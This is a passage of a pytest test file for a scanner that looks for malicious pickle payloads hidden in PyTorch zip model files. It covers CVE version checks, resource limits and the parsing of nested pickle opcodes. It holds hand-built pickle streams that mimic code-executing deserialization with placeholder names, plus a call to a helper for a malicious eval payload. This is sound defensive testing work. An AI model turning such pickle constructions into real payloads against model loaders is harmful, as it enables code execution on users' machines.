        zipf.writestr("archive/entry_0.txt", "data")
        zipf.writestr("archive/entry_1.txt", "data")
    with zipfile.ZipFile(zip_path, "r") as zipf:
        max_archive_entries = len(zipf.infolist()) - 1

    _assert_pytorch_zip_inconclusive_not_cached(
        zip_path,
        tmp_path / "entry-limit-cache",
        "pytorch_zip_entry_limit",
        expected_success=False,
        expected_exit_code=1,
        max_archive_entries=max_archive_entries,
    )


def test_pytorch_zip_version_metadata_limit_is_exit2_and_not_cached(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    zip_path = tmp_path / "oversized-version-metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", b"3" + (b" " * 8))
        zipf.writestr("archive/data.pkl", pickle.dumps({"weights": [1, 2, 3]}))

    monkeypatch.setattr(PyTorchZipScanner, "MAX_VERSION_METADATA_BYTES", 8)
    _assert_pytorch_zip_inconclusive_not_cached(
        zip_path,
        tmp_path / "version-metadata-limit-cache",
        PyTorchZipScanner.VERSION_METADATA_LIMIT_INCONCLUSIVE_REASON,
        expected_success=False,
        expected_exit_code=2,
    )


def test_pytorch_zip_tensor_metadata_parse_failure_is_exit1_and_not_cached(tmp_path: Path) -> None:
    zip_path = tmp_path / "malformed_tensor_metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr("archive/data.pkl", b"\x80\x02B")
        zipf.writestr("archive/data/0", b"\x00" * 24)

    _assert_pytorch_zip_inconclusive_not_cached(
        zip_path,
        tmp_path / "parse-failure-cache",
        "pytorch_zip_tensor_metadata_validation_failed",
        expected_success=False,
        expected_exit_code=1,
    )


def test_pytorch_zip_tensor_metadata_truncation_preserves_origin_warning_precedence(tmp_path: Path) -> None:
    max_pkl_read = 10 * 1024 * 1024
    payload = b"A" * (max_pkl_read + 1024)
    zip_path = tmp_path / "late_tensor_metadata.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("archive/version", "3")
        zipf.writestr(
            "archive/data.pkl",
            b"\x80\x02B"
            + struct.pack("<I", len(payload))
            + payload
            + b"0ctorch._utils\n_rebuild_tensor_v2\n\x8c\x010J"
            + struct.pack("<i", 1_000_000)
            + b".",
        )
        zipf.writestr("archive/data/0", b"\x00" * 24)

    requires_origin_review = import_only_module_requires_origin_review("torch._utils", "_rebuild_tensor_v2")
    requires_source_backed_import_proof = (
        _source_backed_import_requires_initialization_proof(("torch._utils", "_rebuild_tensor_v2"))
        and not module_is_loaded_without_import_hooks("torch._utils")
        and not module_initialization_is_proven_inert("torch._utils")
    )
    warning_expected = requires_origin_review or requires_source_backed_import_proof
    _assert_pytorch_zip_inconclusive_not_cached(
        zip_path,
        tmp_path / "truncation-cache",
        "pytorch_zip_tensor_metadata_validation_truncated",
        expected_success=False,
        expected_exit_code=1 if warning_expected else 2,
    )


# --- CVE-2022-45907 version check tests ---


def test_pytorch_zip_cve_2022_45907_version_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A vulnerable local runtime should trigger CVE-2022-45907."""
    _assert_runtime_cve_version(tmp_path, monkeypatch, "1.13.0", "CVE-2022-45907")


def test_pytorch_zip_cve_2022_45907_fixed_version(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Fixed producer metadata should not trigger CVE-2022-45907."""
    _assert_fixed_cve_metadata(tmp_path, monkeypatch, "1.13.1", "CVE-2022-45907")


# --- CVE-2024-5480 version check tests ---


def test_pytorch_zip_cve_2024_5480_version_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A vulnerable local runtime should trigger CVE-2024-5480."""
    _assert_runtime_cve_version(tmp_path, monkeypatch, "2.2.2", "CVE-2024-5480")


def test_pytorch_zip_cve_2024_5480_fixed_version(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Fixed producer metadata should not trigger CVE-2024-5480."""
    _assert_fixed_cve_metadata(tmp_path, monkeypatch, "2.2.3", "CVE-2024-5480")


# --- CVE-2024-48063 version check tests ---


def test_pytorch_zip_cve_2024_48063_version_check(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A vulnerable local runtime should trigger CVE-2024-48063."""
    _assert_runtime_cve_version(tmp_path, monkeypatch, "2.4.1", "CVE-2024-48063")


def test_pytorch_zip_cve_2024_48063_fixed_version(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Fixed producer metadata should not trigger CVE-2024-48063."""
    _assert_fixed_cve_metadata(tmp_path, monkeypatch, "2.5.0", "CVE-2024-48063")


def test_version_suffix_handling_for_cve_checks() -> None:
    """Version helper should treat unknown suffixes as vulnerable and known post/build as fixed."""
    scanner = PyTorchZipScanner()

    assert scanner._looks_like_pytorch_version("2.10.0a0") is True
    assert scanner._looks_like_pytorch_version("2.2.3rc1") is True

    # Known safe suffixes on fixed base version
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3+cu118", 2, 2, 3) is False
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3.post1", 2, 2, 3) is False

    # Known pre-release suffixes on fix version are still vulnerable
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3a1", 2, 2, 3) is True
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3b1", 2, 2, 3) is True
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3rc1", 2, 2, 3) is True
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3.dev0", 2, 2, 3) is True

    # Short prereleases above the fix release should not become false positives
    assert scanner._is_vulnerable_pytorch_version_for("2.5.1a1", 2, 2, 3) is False
    assert scanner._is_vulnerable_pytorch_version_for("2.5.1b1", 2, 2, 3) is False
    assert scanner._is_vulnerable_pytorch_version("2.6.1a1") is False
    assert scanner._is_vulnerable_pytorch_version_2026("2.10.1a1") is False

    # Prereleases of each fixed version remain vulnerable.
    assert scanner._is_vulnerable_pytorch_version("2.6.0a0") is True
    assert scanner._is_vulnerable_pytorch_version_2026("2.10.0a0") is True

    # Unknown suffix semantics -> conservative vulnerable
    assert scanner._is_vulnerable_pytorch_version_for("2.2.3foobar", 2, 2, 3) is True


@pytest.mark.parametrize("marker", [b"c", b"i"])
@pytest.mark.parametrize("field", ["module", "name"])
@pytest.mark.parametrize("field_size", [32, 65_536, 131_072])
@pytest.mark.parametrize("exhausted", [False, True])
@pytest.mark.parametrize("stream_kind", ["global", "binary", "benign"])
def test_pytorch_zip_name_operand_cannot_claim_nested_numeric_header(
    tmp_path: Path, marker: bytes, field: str, field_size: int, exhausted: bool, stream_kind: str
) -> None:
    decoys = b"c!" * 65 if exhausted else b""
    operand = b"a" * field_size if field == "module" else b"mod\n" + b"a" * field_size
    stream = {
        "global": b"cmod\nrun\n)R.",
        "binary": b"\x80\x04\x8c\x03mod\x8c\x03run\x93)R.",
        "benign": b"N.",
    }[stream_kind]
    value = decoys + marker + operand + b"\x8b" + len(stream).to_bytes(4, "little") + stream + b"."
    security_signal = stream_kind != "benign"

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "name-operand.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("exhausted", [False, True])
@pytest.mark.parametrize(
    ("stream", "security_signal"),
    [
        (b"cmod\nrun\n.", True),
        (b"cmod\nrun\n)R.", True),
        (b"\x80\x04\x8c\x03mod\x8c\x03run\x93)R.", True),
        (b"!mod\nrun\n.", False),
        (b"\x04N.", False),
    ],
)
def test_pytorch_zip_invalid_proto_operand_preserves_complete_nested_stream(
    tmp_path: Path, exhausted: bool, stream: bytes, security_signal: bool
) -> None:
    decoys = b"c!" * 65 if exhausted else b""
    value = decoys + b"\x80" + stream

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "proto-overlap.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"
        assert result.metadata["pickle_files"] == ["archive/data.pkl"]


@pytest.mark.parametrize("prefix", [b"\x80\x80", b"\x80c!", b"\x80ca", b"\x80\x8b"])
@pytest.mark.parametrize("size", [8192, 65_536])
def test_pytorch_zip_invalid_proto_recovery_bounds_structural_parsing(
    monkeypatch: pytest.MonkeyPatch, prefix: bytes, size: int
) -> None:
    calls = 0
    original = PyTorchZipScanner._has_security_relevant_pickle_opcode

    def counted_parse(value: bytes) -> bool:
        nonlocal calls
        calls += 1
        return original(value)

    monkeypatch.setattr(PyTorchZipScanner, "_has_security_relevant_pickle_opcode", staticmethod(counted_parse))
    noise = prefix * (size // len(prefix))
    payload = b"cmod\nrun\n)R."
    value = noise + payload

    masked = PyTorchZipScanner._raw_nested_window_with_literal_payloads_masked(value, 0, len(value))

    assert masked.endswith(payload)
    assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is True


@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize(
    ("names", "security_signal"),
    [
        ("模块\n运行\n".encode(), True),
        ("pkg.模块\nrun\n".encode(), True),
        ("mod\n运行.method\n".encode(), True),
        ("mód\náct\n".encode(), True),
        (b"foo-bar\nrun\n", True),
        (b"foo$bar\nrun\n", True),
        (b"foo bar\nrun\n", True),
        (b"foo/bar\nrun\n", True),
        (b"mod\nrun-name\n", True),
        (b"$mod\nrun\n", True),
        (b"1mod\nrun\n", True),
        (b"mod\n run\n", True),
        (b"\xffmod\nrun\n", False),
        (b"mod\n\xffrun\n", False),
    ],
)
def test_pytorch_zip_exhausted_candidates_preserve_utf8_names(
    tmp_path: Path, later_window: bool, names: bytes, security_signal: bool
) -> None:
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    padding = b"!" * (65_536 if later_window else 0)
    stream = b"c" + names + b"."
    if security_signal:
        seen_names: list[tuple[str, str]] = []

        class NameRecordingUnpickler(pickle.Unpickler):
            def find_class(self, module: str, name: str) -> type[object]:
                seen_names.append((module, name))
                return object

        NameRecordingUnpickler(io.BytesIO(stream)).load()
        module_name, symbol_name = names.decode("utf-8").splitlines()
        assert seen_names == [(module_name, symbol_name)]
    value = decoys + padding + stream

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "utf8-name.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("opcode", [b"c", b"i"])
@pytest.mark.parametrize(
    "names",
    [
        b"foo-bar\nrun\n",
        b"foo$bar\nrun\n",
        b"foo/bar\nrun\n",
        b"mod\nrun name\n",
        "模块\n运行\n".encode(),
        "mód\nrun\n".encode(),
        "mod\né\n".encode(),
        b"mod\n\xffrun\n",
    ],
)
def test_pytorch_zip_fallback_name_encoding_matches_unpickler(opcode: bytes, names: bytes) -> None:
    stream = (b"(" if opcode == b"i" else b"") + opcode + names + b"."
    seen_names: list[tuple[str, str]] = []

    class NameRecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen_names.append((module, name))
            return object

    try:
        decoded = names.decode("utf-8" if opcode == b"c" else "ascii")
    except UnicodeDecodeError:
        with pytest.raises(UnicodeDecodeError):
            NameRecordingUnpickler(io.BytesIO(stream)).load()
        expected_signal = False
    else:
        NameRecordingUnpickler(io.BytesIO(stream)).load()
        module_name, symbol_name = decoded.splitlines()
        assert seen_names == [(module_name, symbol_name)]
        expected_signal = True

    assert (
        PyTorchZipScanner._raw_nested_security_pickle_candidate_budget_exhausted_needs_scan(stream) is expected_signal
    )


@pytest.mark.parametrize("noise", [b"Q!", b"QN0!"])
@pytest.mark.parametrize("security_tail", [False, True])
def test_pytorch_zip_rejected_persistent_id_parses_share_budget(
    monkeypatch: pytest.MonkeyPatch, noise: bytes, security_tail: bool
) -> None:
    calls = 0
    original = PyTorchZipScanner._raw_nested_persistent_id_candidate_should_scan

    def counted_parse(candidate: bytes, candidate_is_prefix: bool) -> bool:
        nonlocal calls
        calls += 1
        assert calls <= pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES
        return original(candidate, candidate_is_prefix)

    monkeypatch.setattr(
        PyTorchZipScanner, "_raw_nested_persistent_id_candidate_should_scan", staticmethod(counted_parse)
    )
    value = noise * 4096 + (b"Q." if security_tail else b"N.")

    assert PyTorchZipScanner._raw_nested_persistent_id_opcode_seen(value, [64]) is (security_tail or noise == b"QN0!")


def test_pytorch_zip_persistent_id_parse_budget_failure_is_explicit(tmp_path: Path) -> None:
    value = b"c!" * 65 + b"QN0!" * 256 + b"N."
    result = _scan_referenced_float_storage_blob(tmp_path, "persistent-id-budget.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any("could not be inspected for hidden pickle payloads" in issue.message for issue in result.issues)
    _assert_pytorch_zip_inconclusive_not_cached(
        tmp_path / "persistent-id-budget.pt",
        tmp_path / "persistent-id-cache",
        "pytorch_zip_pickle_discovery_incomplete",
        expected_success=False,
        expected_exit_code=2,
    )


def _nested_literals_after_candidate_exhaustion(layers: int) -> bytes:
    value = b"N."
    decoys = b"c!" * (pytorch_zip_scanner_module._MAX_RAW_NESTED_PICKLE_CANDIDATES + 1)
    padding = b"!" * pytorch_zip_scanner_module._PICKLE_DISCOVERY_LONG_PROBE_BYTES
    for _ in range(layers):
        value = decoys + padding + b"B" + len(value).to_bytes(4, "little") + value + b"."
    return value


@pytest.mark.parametrize("mode", ["raw", "decoded", "trailing"])
@pytest.mark.parametrize("layers", [1, 8, 9, 12])
def test_pytorch_zip_candidate_fallback_preserves_nested_literal_depth(
    monkeypatch: pytest.MonkeyPatch, mode: str, layers: int
) -> None:
    depths: list[int] = []
    limit = pytorch_zip_scanner_module._MAX_NESTED_LITERAL_SCAN_DEPTH
    original = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle

    def tracked_scan(
        value: bytes,
        *,
        fail_closed_on_candidate_budget: bool = True,
        nested_literal_depth: int = 0,
        search_end: int | None = None,
        initial_candidate_offset: int | None = None,
        sample_is_prefix: bool = False,
        work_budget_remaining: list[int] | None = None,
    ) -> bool:
        depths.append(nested_literal_depth)
        assert len(depths) <= limit + 2
        assert nested_literal_depth <= limit + 1
        return original(
            value,
            fail_closed_on_candidate_budget=fail_closed_on_candidate_budget,
            nested_literal_depth=nested_literal_depth,
            search_end=search_end,
            initial_candidate_offset=initial_candidate_offset,
            sample_is_prefix=sample_is_prefix,
            work_budget_remaining=work_budget_remaining,
        )

    monkeypatch.setattr(PyTorchZipScanner, "_literal_value_has_raw_nested_security_pickle", staticmethod(tracked_scan))
    value = _nested_literals_after_candidate_exhaustion(layers)
    if mode == "trailing":
        result = PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
    else:
        result = PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(
            value, fail_closed_on_candidate_budget=mode == "raw"
        )

    assert result is (layers > limit)
    assert max(depths) == min(layers, limit + 1)


def test_pytorch_zip_nested_literal_depth_failure_is_explicit(tmp_path: Path) -> None:
    value = _nested_literals_after_candidate_exhaustion(pytorch_zip_scanner_module._MAX_NESTED_LITERAL_SCAN_DEPTH + 1)
    result = _scan_referenced_float_storage_blob(tmp_path, "nested-depth.pt", b"X\xff\xff\xff\x7f" + value)

    assert result.success is False
    assert result.metadata["scan_outcome"] == INCONCLUSIVE_SCAN_OUTCOME
    assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    assert any("could not be inspected for hidden pickle payloads" in issue.message for issue in result.issues)
    _assert_pytorch_zip_inconclusive_not_cached(
        tmp_path / "nested-depth.pt",
        tmp_path / "nested-depth-cache",
        "pytorch_zip_pickle_discovery_incomplete",
        expected_success=False,
        expected_exit_code=2,
    )


@pytest.mark.parametrize("opcode", [b"c", b"i"])
@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("name", [b"!K\xffN", b"!K\xc3\xa9N", b"!KxN"])
def test_pytorch_zip_fallback_names_keep_original_operand_bytes(
    tmp_path: Path, opcode: bytes, later_window: bool, field: int, name: bytes
) -> None:
    names = [b"mod", b"run"]
    names[field] = name
    stream = (b"(" if opcode == b"i" else b"") + opcode + b"\n".join(names) + b"\n."
    try:
        name.decode("utf-8" if opcode == b"c" else "ascii")
    except UnicodeDecodeError:
        security_signal = False
    else:
        security_signal = True
    value = b"c\xff" * 65 + b"!" * (65_536 if later_window else 0) + stream

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
        is security_signal
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "original-name-bytes.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("prefix", [b"\xff", b"\xc3\xa9", b"valid"])
def test_pytorch_zip_truncated_inst_names_validate_available_encoding(
    tmp_path: Path, field: int, prefix: bytes
) -> None:
    value = b"c!" * 65 + b"(i" + (b"mod\n" if field else b"") + prefix
    security_signal = prefix == b"valid"

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is security_signal
    result = _scan_referenced_float_storage_blob(tmp_path, "partial-inst-name.pt", b"X\xff\xff\xff\x7f" + value)
    if security_signal:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("leading_inst_count", [1, 512])
@pytest.mark.parametrize("marked_tail", [False, True])
def test_pytorch_zip_truncated_inst_decoy_preserves_later_marked_candidate(
    tmp_path: Path, leading_inst_count: int, marked_tail: bool
) -> None:
    value = b"c!" * 65 + b"i!" * leading_inst_count
    value += b"(iio\n" + b"a" * 65_536 + b"\n." if marked_tail else b"N."

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is marked_tail
    assert (
        PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False)
        is marked_tail
    )
    result = _scan_referenced_float_storage_blob(tmp_path, "overlapping-inst.pt", b"X\xff\xff\xff\x7f" + value)
    if marked_tail:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        _assert_pytorch_zip_inconclusive_not_cached(
            tmp_path / "overlapping-inst.pt",
            tmp_path / "overlapping-inst-cache",
            "pytorch_zip_pickle_discovery_incomplete",
            expected_success=False,
            expected_exit_code=2,
        )
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("unit", [b"c\xff", b"c\xc3", b"i\xff", b"i\xc3", b"cabc\xff", b"iabc\xff"])
@pytest.mark.parametrize("size", [8192, 32768])
@pytest.mark.parametrize("security_signal", [False, True])
def test_pytorch_zip_rejected_name_copy_work_is_linear(unit: bytes, size: int, security_signal: bool) -> None:
    class CountingBytes(bytes):
        copied_bytes = 0

        def __getitem__(self, key: Any) -> Any:
            result = super().__getitem__(key)
            if isinstance(result, bytes):
                type(self).copied_bytes += len(result)
            return result

    tail = b"cmod\nrun\n." if unit.startswith(b"c") else b"(imod\nrun\n."
    value = CountingBytes(unit * (size // len(unit)) + b"\n\n" + (tail if security_signal else b"N."))
    signal = (
        PyTorchZipScanner._raw_nested_proto0_global_ref_seen(value)
        if unit.startswith(b"c")
        else PyTorchZipScanner._raw_nested_proto0_inst_ref_seen(value, [64])
    )

    assert signal is security_signal
    assert CountingBytes.copied_bytes <= 64 * len(value)


@pytest.mark.parametrize("opcode", [b"c", b"i"])
@pytest.mark.parametrize("names", [b"\nrun\n", b"mod\n\n", b"\n\n"])
@pytest.mark.parametrize("later_window", [False, True])
def test_pytorch_zip_empty_name_fields_are_disproven(
    tmp_path: Path, opcode: bytes, names: bytes, later_window: bool
) -> None:
    stream = (b"(" if opcode == b"i" else b"") + opcode + names + b"."
    seen: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen.append((module, name))
            return object

    with pytest.raises(pickle.UnpicklingError):
        RecordingUnpickler(io.BytesIO(stream)).load()
    assert seen == []
    value = b"c\xff" * 65 + b"!" * (65_536 if later_window else 0) + stream

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is False
    result = _scan_referenced_float_storage_blob(tmp_path, "empty-pickle-name.pt", b"X\xff\xff\xff\x7f" + value)
    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"
    assert "scan_outcome" not in result.metadata
    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value + b"cmod\nrun\n.") is True


@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("prefix_length", [61, 62, 63, 64])
@pytest.mark.parametrize(("opcode", "suffix"), [(b"c", "é"), (b"c", "中"), (b"c", "😀"), (b"i", "é")])
def test_pytorch_zip_name_validation_preserves_multibyte_boundaries(
    field: int, prefix_length: int, opcode: bytes, suffix: str
) -> None:
    names = [b"mod", b"run"]
    names[field] = b"a" * prefix_length + suffix.encode()
    stream = (b"(" if opcode == b"i" else b"") + opcode + b"\n".join(names) + b"\n."
    seen: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen.append((module, name))
            return object

    if opcode == b"c":
        RecordingUnpickler(io.BytesIO(stream)).load()
        assert seen == [(names[0].decode(), names[1].decode())]
    else:
        with pytest.raises(UnicodeDecodeError):
            RecordingUnpickler(io.BytesIO(stream)).load()
        assert seen == []

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(b"c\xff" * 65 + stream) is bool(seen)


@pytest.mark.parametrize("opcode", [b"c", b"i"])
@pytest.mark.parametrize("field", [0, 1])
def test_pytorch_zip_name_validation_matches_runtime_for_each_byte(opcode: bytes, field: int) -> None:
    values = [b""] + [bytes([value]) for value in range(256) if value != ord("\n")]
    seen: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen.append((module, name))
            return object

    for value in values:
        seen.clear()
        names = [b"mod", b"run"]
        names[field] = value
        stream = (b"(" if opcode == b"i" else b"") + opcode + b"\n".join(names) + b"\n."
        with suppress(UnicodeDecodeError, pickle.UnpicklingError):
            RecordingUnpickler(io.BytesIO(stream)).load()
        name_end, _next_start, _truncated = PyTorchZipScanner._raw_nested_proto0_name_end(
            stream, 1 if opcode == b"i" else 0, len(stream)
        )
        assert (name_end is not None) is bool(seen), (opcode, field, value)


@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("later_window", [False, True])
@pytest.mark.parametrize("valid", [False, True])
@pytest.mark.parametrize("name_prefix", [b"a", b"!"])
def test_pytorch_zip_long_global_name_crosses_fallback_windows(
    tmp_path: Path, field: int, later_window: bool, valid: bool, name_prefix: bytes
) -> None:
    names = [b"mod", b"run"]
    names[field] = (b"" if valid else b"\xff") + name_prefix + b"a" * 70_000
    stream = b"c" + b"\n".join(names) + b"\n."
    seen: list[tuple[str, str]] = []

    class RecordingUnpickler(pickle.Unpickler):
        def find_class(self, module: str, name: str) -> type[object]:
            seen.append((module, name))
            return object

    if valid:
        RecordingUnpickler(io.BytesIO(stream)).load()
        assert seen == [(names[0].decode(), names[1].decode())]
    else:
        with pytest.raises(UnicodeDecodeError):
            RecordingUnpickler(io.BytesIO(stream)).load()
        assert not seen
    value = b"c\xff" * 65 + b"!" * (65_536 if later_window else 0) + stream

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is valid
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is valid
    result = _scan_referenced_float_storage_blob(tmp_path, "long-global-name.pt", b"X\xff\xff\xff\x7f" + value)
    if valid:
        assert result.success is False
        assert "pytorch_zip_pickle_discovery_incomplete" in result.metadata["scan_outcome_reasons"]
        _assert_pytorch_zip_inconclusive_not_cached(
            tmp_path / "long-global-name.pt",
            tmp_path / "long-global-cache",
            "pytorch_zip_pickle_discovery_incomplete",
            expected_success=False,
            expected_exit_code=2,
        )
    else:
        assert result.success is True
        assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize(
    "tail", [b"c", b"c" + b"!" * 70_000, b"cmod\n" + b"!" * 70_000], ids=["opcode_only", "module", "symbol"]
)
@pytest.mark.parametrize("later_window", [False, True])
def test_pytorch_zip_eof_global_name_near_matches_stay_inert(tmp_path: Path, tail: bytes, later_window: bool) -> None:
    value = b"c\xff" * 65 + b"!" * (65_536 if later_window else 0) + tail

    assert PyTorchZipScanner._literal_value_has_raw_nested_security_pickle(value) is False
    assert PyTorchZipScanner._trailing_candidate_has_raw_nested_security_pickle(value, sample_is_prefix=False) is False
    result = _scan_referenced_float_storage_blob(tmp_path, "incomplete-global-name.pt", b"X\xff\xff\xff\x7f" + value)
    assert result.success is True
    assert result.metadata.get("pickle_verdict") == "clean"


@pytest.mark.parametrize("field", [0, 1])
@pytest.mark.parametrize("valid_prefix", [False, True])
def test_pytorch_zip_cross_window_global_name_validation_is_bounded(
    monkeypatch: pytest.MonkeyPatch, field: int, valid_prefix: bool
) -> None:
    class CountingBytes(bytes):
        copied_bytes = 0

        def __getitem__(self, key: Any) -> Any:
            result = super().__getitem__(key)
            if isinstance(result, bytes):
                self.copied_bytes += len(result)
            return result

    budget = 256
    monkeypatch.setattr(pytorch_zip_scanner_module, "_PICKLE_DISCOVERY_PADDING_PROBE_BUDGET_BYTES", budget)
    names = [b"mod", b"run"]
    names[field] = (b"" if valid_prefix else b"\xff") + b"a" * 1024
    source = CountingBytes(b"!" * 17 + b"c" + b"\n".join(names) + b"\n.")
    window = source[17:145]
    source.copied_bytes = 0

    assert (
        PyTorchZipScanner._raw_nested_proto0_global_ref_seen(window, original_value=source, original_offset=17)
        is valid_prefix
    )
    assert 0 < source.copied_bytes <= budget


def _nested_zip_fixture(tmp_path: Path) -> tuple[Path, Path]:
    nested_zip = tmp_path / "nested.zip"
    with zipfile.ZipFile(nested_zip, "w") as archive:
        archive.writestr("payload.pkl", _malicious_eval_pickle_payload())

    zip_path = tmp_path / "nested_payload.pt"
    with zipfile.ZipFile(zip_path, "w") as zipf:
        zipf.writestr("version", "3")
        zipf.writestr("data.pkl", pickle.dumps({"weights": [1, 2, 3]}, protocol=4))
        zipf.write(nested_zip, "archive/nested.zip")
    return nested_zip, zip_path


def _record_nested_zip_scan(calls: list[str], /, path: str, config: dict[str, object] | None = None) -> ScanResult:
    calls.append(path)
    nested_result = ScanResult(scanner_name="zip")
    nested_result.finish(success=True)
    return nested_result


def _assert_referenced_storage_critical(model_path: Path, storage_blob: bytes) -> None:
    result = _scan_referenced_float_storage(model_path, storage_blob, pad_with=b" ")

    assert "archive/data/0" in result.metadata["pickle_files"]
    assert any(
        issue.severity == IssueSeverity.CRITICAL and issue.details.get("pickle_filename") == "archive/data/0"
        for issue in result.issues
    )


def _assert_static_getattr_source_s115(tmp_path: Path, monkeypatch: pytest.MonkeyPatch, source_text: str) -> None:
    _write_ultralytics_head_source(
        tmp_path,
        monkeypatch,
        source_text,
    )
    model_path = _write_getattr_reconstruction_zip(tmp_path, _static_getattr_reduce_payload())

    result = PyTorchZipScanner().scan(str(model_path))

    assert _critical_s115_getattr_issues(result)


def _assert_rebound_framework_subprocess(
    tmp_path: Path,
    model_path: Path,
    marker: Path,
    site_packages: Path,
    script: str,
    import_reference: str,
) -> None:
    completed = subprocess.run(
        [sys.executable, "-c", script, str(model_path), str(marker)],
        check=False,
        env=_preimport_rebound_subprocess_env(tmp_path, site_packages),
        capture_output=True,
        text=True,
    )

    assert completed.returncode == 0, completed.stderr
    output = json.loads(completed.stdout)
    assert output["marker_before_unpickle"] is False
    assert output["marker_after_unpickle"] is True
    assert output["pickle_verdict"] in {"suspicious", "malicious"}
    assert not (output["success"] is True and output["pickle_verdict"] == "clean" and not output["issues"])
    assert any(
        issue["rule_code"] == "NON_ALLOWLISTED_GLOBAL" and issue["import_reference"] == import_reference
        for issue in output["issues"]
    )


def _assert_non_ascii_storage_key(tmp_path: Path, storage_key: str, filename: str, member_name: str) -> None:
    payload = _pytorch_storage_persistent_id_payload(storage_key)
    model_path = create_mock_pytorch_zip(tmp_path / filename, with_pickle=False)
